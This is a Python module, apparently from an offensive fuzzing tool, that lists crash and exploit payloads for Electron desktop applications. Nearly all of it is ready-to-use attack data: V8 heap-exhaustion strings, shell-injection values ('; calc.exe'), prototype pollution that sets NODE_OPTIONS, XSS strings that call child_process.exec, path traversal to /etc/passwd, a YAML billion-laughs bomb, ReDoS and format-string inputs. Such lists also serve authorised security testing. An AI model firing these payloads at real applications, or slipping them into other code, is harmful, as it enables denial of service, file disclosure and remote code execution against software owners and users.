"""
electron_payloads.py — Electron / Chromium Specific Crash Payloads
===================================================================
Replaces generic payloads.py with attack types that actually crash
or exploit Electron thick clients.

Categories:
  1. V8 Heap Exhaustion       — crash the renderer process
  2. IPC Injection            — reach Node.js via ipcRenderer
  3. Prototype Pollution      — corrupt JS object hierarchy
  4. Path Traversal           — exploit fs/shell calls in Node
  5. XSS → Node Escalation    — innerHTML + nodeIntegration
  6. Parser Bombs             — JSON/YAML/Markdown/RegEx
  7. Unicode / Encoding Edge  — V8 string handling bugs
  8. Format String            — older Electron / NAN bindings
"""

def get_payloads():
    payloads = []

    # ══════════════════════════════════════════════════════════════════
    # CATEGORY 1 — V8 HEAP EXHAUSTION
    # Target: any Electron app renderer process
    # Effect: renderer crashes with "Aw, Snap" / OOM kill
    # Confidence: HIGH — V8 heap is ~1.5GB by default
    # ══════════════════════════════════════════════════════════════════

    payloads += [
        {
            'id':   'V8_HEAP_32MB',
            'type': 'V8 Heap Exhaustion',
            'hint': 'renderer_crash',
            'data': 'A' * (32 * 1024 * 1024),   # 32MB
        },
        {
            'id':   'V8_HEAP_128MB',
            'type': 'V8 Heap Exhaustion',
            'hint': 'renderer_crash',
            'data': 'A' * (128 * 1024 * 1024),  # 128MB
        },
        {
            'id':   'V8_HEAP_512MB',
            'type': 'V8 Heap Exhaustion',
            'hint': 'renderer_crash_high',
            'data': 'A' * (512 * 1024 * 1024),  # 512MB — almost certain crash
        },
        {
            'id':   'V8_HEAP_UNICODE_64MB',
            'type': 'V8 Heap Exhaustion Unicode',
            'hint': 'renderer_crash',
            # Unicode strings cost 2 bytes each in V8 — more pressure per char
            'data': '\u4e2d\u6587' * (32 * 1024 * 1024 // 2),
        },
        {
            'id':   'V8_HEAP_SURROGATE_32MB',
            'type': 'V8 Heap Exhaustion Surrogate',
            'hint': 'renderer_crash',
            # Unpaired surrogates — trigger V8 string normalization paths
            'data': '\ud800\udfff' * (16 * 1024 * 1024),
        },
    ]

    # ══════════════════════════════════════════════════════════════════
    # CATEGORY 2 — IPC INJECTION
    # Target: apps with nodeIntegration=true (older Electron, enterprise apps)
    # Effect: payload reaches Node.js main process via ipcRenderer
    # Confidence: HIGH if nodeIntegration=true (check ipc_monitor output)
    # ══════════════════════════════════════════════════════════════════

    payloads += [
        {
            'id':   'IPC_NULL_BYTE',
            'type': 'IPC Injection',
            'hint': 'ipc_parser_crash',
            'data': 'test\x00injection\x00payload',
        },
        {
            'id':   'IPC_JSON_BOMB',
            'type': 'IPC Injection JSON',
            'hint': 'ipc_parser_crash',
            # Deep JSON nesting — crashes naive JSON.parse implementations
            'data': '{' * 10000 + '"x":1' + '}' * 10000,
        },
        {
            'id':   'IPC_LARGE_JSON',
            'type': 'IPC Injection Large JSON',
            'hint': 'ipc_memory',
            # Large JSON object — tests Node.js JSON parser memory limits
            'data': '{"key":"' + 'A' * (8 * 1024 * 1024) + '"}',
        },
        {
            'id':   'IPC_PATH_TRAVERSAL',
            'type': 'IPC Path Traversal',
            'hint': 'file_system_access',
            'data': '../../../../../../../etc/passwd\x00',
        },
        {
            'id':   'IPC_PATH_TRAVERSAL_WIN',
            'type': 'IPC Path Traversal Windows',
            'hint': 'file_system_access',
            'data': '..\\..\\..\\..\\..\\Windows\\System32\\drivers\\etc\\hosts',
        },
        {
            'id':   'IPC_SHELL_INJECTION',
            'type': 'IPC Shell Injection',
            'hint': 'rce_attempt',
            'data': '; calc.exe',
        },
        {
            'id':   'IPC_SHELL_INJECTION2',
            'type': 'IPC Shell Injection',
            'hint': 'rce_attempt',
            'data': '$(calc.exe)',
        },
        {
            'id':   'IPC_SHELL_INJECTION3',
            'type': 'IPC Shell Injection',
            'hint': 'rce_attempt',
            'data': '`calc.exe`',
        },
    ]

    # ══════════════════════════════════════════════════════════════════
    # CATEGORY 3 — PROTOTYPE POLLUTION
    # Target: apps with nodeIntegration=true, no input sanitization
    # Effect: corrupt global JS object prototype → crash or RCE
    # Confidence: MEDIUM — depends on how app uses input object
    # ══════════════════════════════════════════════════════════════════

    payloads += [
        {
            'id':   'PROTO_BASIC',
            'type': 'Prototype Pollution',
            'hint': 'js_corruption',
            'data': '{"__proto__":{"polluted":true}}',
        },
        {
            'id':   'PROTO_CONSTRUCTOR',
            'type': 'Prototype Pollution Constructor',
            'hint': 'js_corruption',
            'data': '{"constructor":{"prototype":{"polluted":true}}}',
        },
        {
            'id':   'PROTO_NODE_OPTIONS',
            'type': 'Prototype Pollution NODE_OPTIONS',
            'hint': 'rce_attempt',
            'data': '{"__proto__":{"NODE_OPTIONS":"--inspect=0.0.0.0:9229"}}',
        },
        {
            'id':   'PROTO_ENV',
            'type': 'Prototype Pollution env',
            'hint': 'rce_attempt',
            'data': '{"__proto__":{"env":{"NODE_OPTIONS":"--require /tmp/x"}}}',
        },
        {
            'id':   'PROTO_DEEP',
            'type': 'Prototype Pollution Deep',
            'hint': 'js_corruption',
            'data': ('{"a":{"__proto__":{"b":{"__proto__":{"c":{"__proto__":'
                     '{"polluted":true}}}}}}}'),
        },
    ]

    # ══════════════════════════════════════════════════════════════════
    # CATEGORY 4 — PARSER BOMBS
    # Target: apps that parse input as JSON/YAML/Markdown/XML/RegEx
    # Effect: CPU spike → hang → crash
    # Confidence: HIGH for apps like Postman, Obsidian, MongoDB Compass
    # ══════════════════════════════════════════════════════════════════

    # ReDoS — catastrophic backtracking in common regex patterns
    payloads += [
        {
            'id':   'REDOS_EMAIL',
            'type': 'ReDoS Email Regex',
            'hint': 'cpu_spike_hang',
            # Triggers catastrophic backtracking in naive email validators
            'data': 'a' * 50 + '@' + 'a' * 50 + '.' + 'a' * 50,
        },
        {
            'id':   'REDOS_URL',
            'type': 'ReDoS URL Regex',
            'hint': 'cpu_spike_hang',
            'data': 'http://' + 'a' * 10000 + '.com/' + 'a' * 10000,
        },
        {
            'id':   'JSON_DEEP_NEST',
            'type': 'JSON Deep Nesting',
            'hint': 'parser_crash',
            'data': '[' * 100000 + '1' + ']' * 100000,
        },
        {
            'id':   'JSON_LARGE_NUMBER',
            'type': 'JSON Large Number',
            'hint': 'parser_edge',
            'data': '9' * 10000,
        },
        {
            'id':   'YAML_BOMB',
            'type': 'YAML Billion Laughs',
            'hint': 'parser_crash',
            # Classic YAML bomb — crashes js-yaml without safeLoad
            'data': (
                'a: &a ["lol","lol","lol","lol","lol","lol","lol","lol","lol"]\n'
                'b: &b [*a,*a,*a,*a,*a,*a,*a,*a,*a]\n'
                'c: &c [*b,*b,*b,*b,*b,*b,*b,*b,*b]\n'
                'd: &d [*c,*c,*c,*c,*c,*c,*c,*c,*c]\n'
                'e: &e [*d,*d,*d,*d,*d,*d,*d,*d,*d]\n'
                'f: &f [*e,*e,*e,*e,*e,*e,*e,*e,*e]\n'
                'g: &g [*f,*f,*f,*f,*f,*f,*f,*f,*f]\n'
                'h: &h [*g,*g,*g,*g,*g,*g,*g,*g,*g]\n'
                'i: &i [*h,*h,*h,*h,*h,*h,*h,*h,*h]\n'
            ),
        },
        {
            'id':   'MARKDOWN_BOMB',
            'type': 'Markdown Parser Bomb',
            'hint': 'parser_crash',
            # Deeply nested markdown — crashes naive recursive parsers
            'data': '> ' * 10000 + 'text' + '\n' * 1000,
        },
        {
            'id':   'REGEX_BOMB',
            'type': 'Regex Catastrophic Backtrack',
            'hint': 'cpu_spike',
            'data': 'a' * 100 + '!',
        },
    ]

    # ══════════════════════════════════════════════════════════════════
    # CATEGORY 5 — XSS → NODE ESCALATION
    # Target: apps rendering user input as HTML with nodeIntegration=true
    # Effect: script execution in Node context → RCE
    # Confidence: HIGH for apps using innerHTML without sanitization
    # ══════════════════════════════════════════════════════════════════

    payloads += [
        {
            'id':   'XSS_SCRIPT_TAG',
            'type': 'XSS Script Tag',
            'hint': 'xss_attempt',
            'data': '<script>require("child_process").exec("calc.exe")</script>',
        },
        {
            'id':   'XSS_IMG_ONERROR',
            'type': 'XSS img onerror',
            'hint': 'xss_attempt',
            'data': '<img src=x onerror="require(\'child_process\').exec(\'calc.exe\')">',
        },
        {
            'id':   'XSS_SVG',
            'type': 'XSS SVG onload',
            'hint': 'xss_attempt',
            'data': '<svg onload="require(\'child_process\').exec(\'calc.exe\')">',
        },
        {
            'id':   'XSS_IFRAME',
            'type': 'XSS iframe srcdoc',
            'hint': 'xss_attempt',
            'data': '<iframe srcdoc="<script>alert(1)</script>">',
        },
        {
            'id':   'XSS_TEMPLATE_LITERAL',
            'type': 'XSS Template Literal',
            'hint': 'xss_attempt',
            'data': '${require("child_process").execSync("whoami").toString()}',
        },
        {
            'id':   'XSS_ANGULAR',
            'type': 'XSS Angular Template',
            'hint': 'xss_attempt',
            'data': '{{constructor.constructor("return process")().env}}',
        },
    ]

    # ══════════════════════════════════════════════════════════════════
    # CATEGORY 6 — UNICODE / ENCODING EDGE CASES
    # Target: any Electron app — V8 string handling
    # Effect: crash in string normalization, display rendering
    # Confidence: MEDIUM
    # ══════════════════════════════════════════════════════════════════

    payloads += [
        {
            'id':   'UNICODE_NULL_BYTES',
            'type': 'Unicode Null Bytes',
            'hint': 'string_edge',
            'data': 'test\x00\x00\x00null\x00injection',
        },
        {
            'id':   'UNICODE_SURROGATES',
            'type': 'Unpaired Surrogates',
            'hint': 'v8_string_edge',
            'data': '\ud800\ud800\udfff\udfff' * 1000,
        },
        {
            'id':   'UNICODE_BIDI',
            'type': 'Unicode BiDi Override',
            'hint': 'display_corruption',
            'data': '\u202e' + 'A' * 1000 + '\u202c',
        },
        {
            'id':   'UNICODE_OVERLONG',
            'type': 'Unicode Overlong Sequence',
            'hint': 'encoding_edge',
            'data': '\xc0\xaf' * 500,
        },
        {
            'id':   'UNICODE_MAX_CODEPOINT',
            'type': 'Unicode Max Codepoint',
            'hint': 'v8_string_edge',
            'data': '\U0010ffff' * 10000,
        },
        {
            'id':   'UNICODE_ZALGO',
            'type': 'Zalgo Text Combining',
            'hint': 'render_crash',
            # Excessive combining characters — crashes some text renderers
            'data': ('Z\u0300\u0301\u0302\u0303\u0304\u0305\u0306\u0307'
                     '\u0308\u0309\u030a\u030b\u030c\u030d\u030e\u030f') * 5000,
        },
    ]

    # ══════════════════════════════════════════════════════════════════
    # CATEGORY 7 — ELECTRON-SPECIFIC PROTOCOL PAYLOADS
    # Target: apps using custom protocol handlers (app://, file://)
    # Effect: path confusion, file access outside sandbox
    # ══════════════════════════════════════════════════════════════════

    payloads += [
        {
            'id':   'PROTO_FILE_TRAVERSAL',
            'type': 'File Protocol Traversal',
            'hint': 'file_access',
            'data': 'file:///C:/Windows/System32/drivers/etc/hosts',
        },
        {
            'id':   'PROTO_APP_ESCAPE',
            'type': 'App Protocol Escape',
            'hint': 'sandbox_escape',
            'data': 'app://../../../../etc/passwd',
        },
        {
            'id':   'PROTO_JAVASCRIPT',
            'type': 'JavaScript Protocol',
            'hint': 'xss_attempt',
            'data': 'javascript:require("child_process").exec("calc.exe")',
        },
        {
            'id':   'PROTO_DATA_URI',
            'type': 'Data URI XSS',
            'hint': 'xss_attempt',
            'data': 'data:text/html,<script>require("child_process").exec("calc.exe")</script>',
        },
    ]

    # ══════════════════════════════════════════════════════════════════
    # CATEGORY 8 — FORMAT STRINGS + BINARY EDGE CASES
    # Target: native Node addons (NAN/NAPI), older Electron builds
    # ══════════════════════════════════════════════════════════════════

    payloads += [
        {
            'id':   'FMTSTR_CLASSIC',
            'type': 'Format String Classic',
            'hint': 'native_addon_crash',
            'data': '%s%s%s%s%s%s%s%s%s%s%n%n%n%n',
        },
        {
            'id':   'FMTSTR_PERCENT',
            'type': 'Format String Percent',
            'hint': 'native_addon_crash',
            'data': '%' * 10000,
        },
        {
            'id':   'BINARY_ZEROS',
            'type': 'Binary Null Flood',
            'hint': 'string_termination',
            'data': '\x00' * 65536,
        },
        {
            'id':   'BINARY_HIGH_BYTES',
            'type': 'High Byte Flood',
            'hint': 'encoding_crash',
            'data': '\xff\xfe' * 32768,
        },
    ]

    return payloads
